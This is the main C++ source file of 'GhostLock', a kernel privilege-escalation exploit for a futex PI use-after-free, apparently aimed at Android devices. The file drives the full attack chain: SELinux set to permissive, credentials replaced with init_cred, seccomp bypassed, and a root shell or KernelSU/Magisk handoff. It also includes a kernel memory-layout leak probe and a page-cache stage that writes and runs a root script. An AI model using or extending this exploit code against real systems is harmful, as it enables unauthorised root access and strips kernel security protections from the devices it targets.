/*
 * GhostLock — CVE-2026-43499 futex PI UAF exploit
 *
 * W1: SELinux permissive -> W2: cred = init_cred -> W3: seccomp bypass ->
 * independent root shell: ksud late-load + module watch.
 *
 * This translation unit is the thin adapter: parse, run the stage sequence and
 * map the outcome to the process exit code. Setup, attack primitives, victim
 * protocol and stage policy live in their own units under ghostlock::attack,
 * ghostlock::session::victim, ghostlock::race and ghostlock::session::stages.
 */

#include "common.h"

#include "attack/ops.hpp"
#include "kernelsnitch/stride_verify.h"
#include "profile/entry.h"
#include "profile/pipeline_check.h"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"
#include "route/orchestrator.hpp"
#include "session/dirtyfrag_stage.hpp"
#include "session/run_document.hpp"

#include <array>
#include <cstdio>
#include <cstdlib>
#include <memory>
#include <string>
#include <string_view>
#include <unistd.h>

using namespace ghostlock;

/* The run contract's one terminal record on stderr: `GLKVERDICT 1 <code>`
 * (0 success, 1 clean failure, 2 parked failure, 4 layout lost, 5 timing
 * miss/retryable). Written only for `--run` invocations. */
static void emit_verdict(int code) {
    char buf[48];
    const int n = std::snprintf(buf, sizeof buf, "GLKVERDICT 1 %d\n", code);
    if (n > 0 && n < static_cast<int>(sizeof buf)) {
        const ssize_t ignored = write(STDERR_FILENO, buf, static_cast<size_t>(n));
        (void) ignored;
    }
}

int main(int argc, char **argv) {
    bool run_requested = false;
    session::RunDocument run_document;
    /* Line-buffer stdout: the launcher redirects it to the run log file, and a
     * block-buffered stream loses the last seconds of the attack when the
     * device freezes mid-run (observed 2026-10-08: the log trailed the kernel
     * trace by ~2 s at freeze time). */
    std::setvbuf(stdout, nullptr, _IOLBF, 0);
    try {
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        profile_entry::component_ids ids{};

        bool app_call = false;
        bool status_record = false;
        bool probe_stride = false;
        bool w1_only = false;
        const char *dirtyfrag_plan = nullptr;
        const char *dirtyfrag_mode = "full";
        const char *prebuilt_path = nullptr;
        const char *dump_dir = nullptr;
        const char *run_path = nullptr;
        for (int32_t i = 1; i < argc; i++) {
            if (std::string_view(argv[i]) == "--ghostlock-app-call") {
                app_call = true;
            } else if (std::string_view(argv[i]) == "--enable-status-record") {
                status_record = true;
            } else if (std::string_view(argv[i]) == "--probe-stride") {
                probe_stride = true;
            } else if (std::string_view(argv[i]) == "--w1-only") {
                w1_only = true;
            } else if (std::string_view(argv[i]) == "--dirtyfrag" && i + 1 < argc) {
                dirtyfrag_plan = argv[++i];
            } else if (std::string_view(argv[i]) == "--dirtyfrag-mode" && i + 1 < argc) {
                dirtyfrag_mode = argv[++i];
            } else if (std::string_view(argv[i]) == "--load-prebuilt-profile" && i + 1 < argc) {
                prebuilt_path = argv[++i];
            } else if (std::string_view(argv[i]) == "--run" && i + 1 < argc) {
                run_path = argv[++i];
            } else if (std::string_view(argv[i]) == "--dump-kernel-log" && i + 1 < argc) {
                dump_dir = argv[++i];
            } else {
                pr_error("usage: %s [--ghostlock-app-call | --load-prebuilt-profile <json> | --run <run.json>]"
                " [--dump-kernel-log <dir>] [--force-attack] [--enable-status-record]"
                " [--probe-stride] [--w1-only] [--dirtyfrag <plan> [--dirtyfrag-mode full|noshell|noscript]]\n", argv[0]);
                return 1;
            }
        }
        run_requested = run_path != nullptr;
        if (run_path && (app_call || prebuilt_path || dirtyfrag_plan)) {
            pr_error("choose one entrypoint\n");
            emit_verdict(1);
            return 1;
        }
        if (run_path != nullptr) {
            char run_err[256] = {};
            if (session::parse_run_document_file(run_path, &run_document, run_err,
                                                 sizeof(run_err)) != 0) {
                pr_error("run: %s\n",
                         run_err[0] ? run_err : "cannot read the run document");
                emit_verdict(1);
                return 1;
            }
            if (run_document.mode != "ghostlock" && run_document.mode != "dirtyfrag" &&
                run_document.mode != "dirtyfrag_stage") {
                pr_error("run: mode '%s' is not a libghostlock.so operation\n",
                         run_document.mode.c_str());
                emit_verdict(1);
                return 1;
            }
            if (run_document.endgame == "shell" &&
                (run_document.mode == "dirtyfrag" ||
                 run_document.mode == "dirtyfrag_stage")) {
                pr_error("run: endgame=shell is not available for mode %s\n",
                         run_document.mode.c_str());
                emit_verdict(1);
                return 1;
            }
            if (run_document.mode == "dirtyfrag_stage" &&
                run_document.stage_plan.empty()) {
                pr_error("run: mode dirtyfrag_stage requires stage.plan\n");
                emit_verdict(1);
                return 1;
            }
            if (run_document.endgame == "handoff" &&
                run_document.mode != "dirtyfrag" &&
                run_document.handoff_targets.empty()) {
                pr_error("run: endgame=handoff requires handoff.targets\n");
                emit_verdict(1);
                return 1;
            }
            /* The document replaces the env/argv carriers for this
             * invocation: clear the ones it owns, then apply its values. */
            for (const char *name : {"GHOSTLOCK_HOME", "GHOSTLOCK_KSU_LOG",
                                     "GHOSTLOCK_RUN_DIR",
                                     "GHOSTLOCK_GUARD_HELPER_DIR",
                                     "GHOSTLOCK_SGPATCH_DIR",
                                     "GHOSTLOCK_HANDOFF_TARGETS",
                                     "GHOSTLOCK_ROOT_SHELL"}) {
                unsetenv(name);
            }
            auto apply_env = [](const char *name, const std::string &value) {
                if (!value.empty()) setenv(name, value.c_str(), 1);
            };
            if (run_document.work.present) {
                apply_env("GHOSTLOCK_HOME", run_document.work.dir);
                apply_env("GHOSTLOCK_KSU_LOG", run_document.work.ksu_log);
                apply_env("GHOSTLOCK_RUN_DIR", run_document.work.run_dir);
                apply_env("GHOSTLOCK_GUARD_HELPER_DIR", run_document.work.guard_assets);
                apply_env("GHOSTLOCK_SGPATCH_DIR", run_document.work.guard_assets);
                if (!run_document.work.debug.empty()) {
                    dump_dir = run_document.work.debug.c_str();
                }
            }
            if (run_document.endgame == "handoff" &&
                !run_document.handoff_targets.empty()) {
                const std::string wire = session::handoff_targets_wire(run_document);
                setenv("GHOSTLOCK_HANDOFF_TARGETS", wire.c_str(), 1);
            }
            if (run_document.endgame == "shell") {
                setenv("GHOSTLOCK_ROOT_SHELL", "1", 1);
            }
            status_record = run_document.status_record;
            if (run_document.mode == "dirtyfrag_stage") {
                dirtyfrag_plan = run_document.stage_plan.c_str();
                dirtyfrag_mode = run_document.stage_variant.c_str();
            } else {
                prebuilt_path = run_path;
                w1_only = run_document.mode == "dirtyfrag";
            }
        }
        if (app_call && prebuilt_path) {
            pr_error("choose one entrypoint\n");
            return 1;
        }
        if (status_record && !app_call && !run_requested) {
            pr_error("--enable-status-record requires --ghostlock-app-call\n");
            return 1;
        }
        support::run_state::configure(status_record);
        /* Second way, native half: the app has already applied W1 and written
         * the control file; run the page-cache stage and the root script. No
         * profile is loaded — this mode never touches the futex route. */
        if (dirtyfrag_plan != nullptr) {
            if (config::runtime_config_snapshot().init() != 0) {
                pr_error("runtime configuration failed errno=%d\n", errno);
                throw FatalError{};
            }
            /* The stage runs the root script but otherwise never writes it; a
             * full run would leave its own (KernelSU) handoff in place. Write
             * it here from this process's runtime config (GHOSTLOCK_HANDOFF,
             * GHOSTLOCK_MAGISK_BIN), so the module pipeline always runs the
             * Magisk form. safe_mode is not loaded in this mode (false). */
            attack::write_root_script();
            const int32_t stage_rc = session::run_dirtyfrag_stage(dirtyfrag_plan, dirtyfrag_mode);
            if (run_requested) emit_verdict(stage_rc == 0 ? 0 : 1);
            return stage_rc;
        }
        /* Second way: the backend stops after W1 and the frontend handoff is
         * skipped; the app runs the DirtyFrag page-cache stage afterwards. */
        session::g_exploit_session.w1_only = w1_only;

        int32_t loaded;
        if (prebuilt_path != nullptr) {
            loaded = profile_entry::read_profile_file(prebuilt_path, &decoded,
                                                      release_buf.data(),
                                                      release_buf.size(), &ids);
        } else if (app_call) {
            loaded = status_record
                         ? profile_entry::read_profile_frame_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids)
                         : profile_entry::read_profile_stdin(
                               &decoded, release_buf.data(), release_buf.size(), &ids);
        } else {
            pr_error("no entrypoint: pass --ghostlock-app-call or --load-prebuilt-profile <bin>\n");
            return 1;
        }
        if (loaded != 0) {
            /* The mapper printed its one-line reason above. */
            pr_error("cannot load profile\n");
            throw FatalError{};
        }

        /* The app resolved the document's ladder to one engine and wrote it as
         * `mode`; the invocation must match. A mismatch means the two sides
         * disagree about the run's shape: a resolved DirtyFrag run started as
         * the full chain would run the wrong stage, and a GhostLock run stopped
         * after W1 would leave SELinux permissive with no stage to continue.
         * Absent (a parse/preview document carries no `mode`) keeps the
         * previous behaviour. */
        switch (profile::check_pipeline(decoded.meta.pipeline, w1_only)) {
            case profile::PipelineCheck::NotDeclared:
                break;
            case profile::PipelineCheck::Unknown:
                pr_error("profile pipeline=%u is unknown; refusing to run\n",
                         static_cast<unsigned>(decoded.meta.pipeline.value_or(0)));
                throw FatalError{};
            case profile::PipelineCheck::Mismatch:
                pr_error("pipeline mismatch: profile resolved %s, native invoked %s\n",
                         decoded.meta.pipeline == profile::kPipelineDirtyfrag
                             ? "dirtyfrag"
                             : "ghostlock",
                         w1_only ? "with --w1-only" : "as the full chain");
                throw FatalError{};
            case profile::PipelineCheck::Match:
                pr_info("pipeline=%s verified against the invocation\n",
                        decoded.meta.pipeline == profile::kPipelineDirtyfrag
                            ? "dirtyfrag"
                            : "ghostlock");
                break;
        }

        auto &session = session::g_exploit_session;
        if (probe_stride) {
            /* Profile-generation probe: run only the mm_struct leak rounds and
             * print the slab-stride evidence table. The route, the payload page
             * and the handoff are never touched; the app parses the [stride]
             * lines and shows the candidate picker. */
            session.heap.init();
            support::disable_rseq_for_thread();
            kernel::set_unbuffer();
            signal(SIGPIPE, SIG_IGN);
            kernel::set_limit();
            route::reserve_standard_io();
            if (config::runtime_config_snapshot().init() != 0) {
                pr_error("runtime configuration failed errno=%d\n", errno);
                throw FatalError{};
            }
            if (!session.profile.loaded()) attack::install_profile(decoded);
            /* The probe is not route-timed, and the profile's gold-cluster CPUs
             * (4/5) are exactly the ones the vendor core_ctl pauses for
             * seconds at a time; clone_child()'s pin would kill the round.
             * The silver pair 0/1 is always in cpu_active_mask and in the
             * app's cpuset. */
            config::runtime_config_snapshot().main_cpu = 0;
            config::runtime_config_snapshot().consumer_cpu = 1;
            attack::apply_iomem_cache();
            (void) support::probe_mm_stride(0, kernelsnitch::STRIDE_MAX_ROUNDS);
            return 0;
        }
        /* The component selection comes from the wire; the route field is the
         * fallback when a middleware id was not carried. */
        if (ids.middleware == 0) {
            ids.middleware = static_cast<uint16_t>(decoded.route_kind());
        }
        const runtime::ComponentSelection selection{
            static_cast<runtime::FrontendKind>(ids.frontend),
            static_cast<runtime::BackendKind>(ids.backend),
            static_cast<runtime::MiddlewareKind>(ids.middleware),
        };
        if (!runtime::selection_supported(selection)) {
            /* Known-but-unavailable ids land here (unknown ids were rejected at
             * decode time), with the three dimensions named for diagnosis. */
            const std::string frontend(runtime::frontend_name(selection.frontend));
            const std::string backend(runtime::backend_name(selection.backend));
            const std::string middleware(runtime::middleware_name(selection.middleware));
            pr_error("unsupported component selection: frontend=%s backend=%s middleware=%s\n",
                     frontend.c_str(), backend.c_str(), middleware.c_str());
            throw FatalError{};
        }
        /* Batch 4 (D1=B): the orchestrator dispatches the catalogued pipeline
         * directly (backend steps + frontend handoff). DiagnosticStop is a
         * successful early stop (objective already met), not a full run. */
        const runtime::RunResult result = runtime::run_orchestrated_pipeline(
            session, selection, decoded, dump_dir);
        switch (result.code) {
            case runtime::RunCode::Rejected:
                pr_error("orchestrator rejected the component selection\n");
                throw FatalError{};
            case runtime::RunCode::Failed:
                if (run_requested) emit_verdict(1);
                return 1;
            case runtime::RunCode::LayoutLost:
                /* The carrier could not be placed: nothing was planted, and a
                 * same-boot retry is legal (the app shows the retry notice). */
                pr_error("carrier layout: route could not be placed; nothing planted\n");
                if (run_requested) emit_verdict(4);
                return 5;
            case runtime::RunCode::Completed:
            case runtime::RunCode::DiagnosticStop:
                if (run_requested) emit_verdict(0);
                return 0;
        }
        throw FatalError{};
    } catch (const FatalError &) {
        if (run_requested) emit_verdict(1);
        return 1;
    }
}
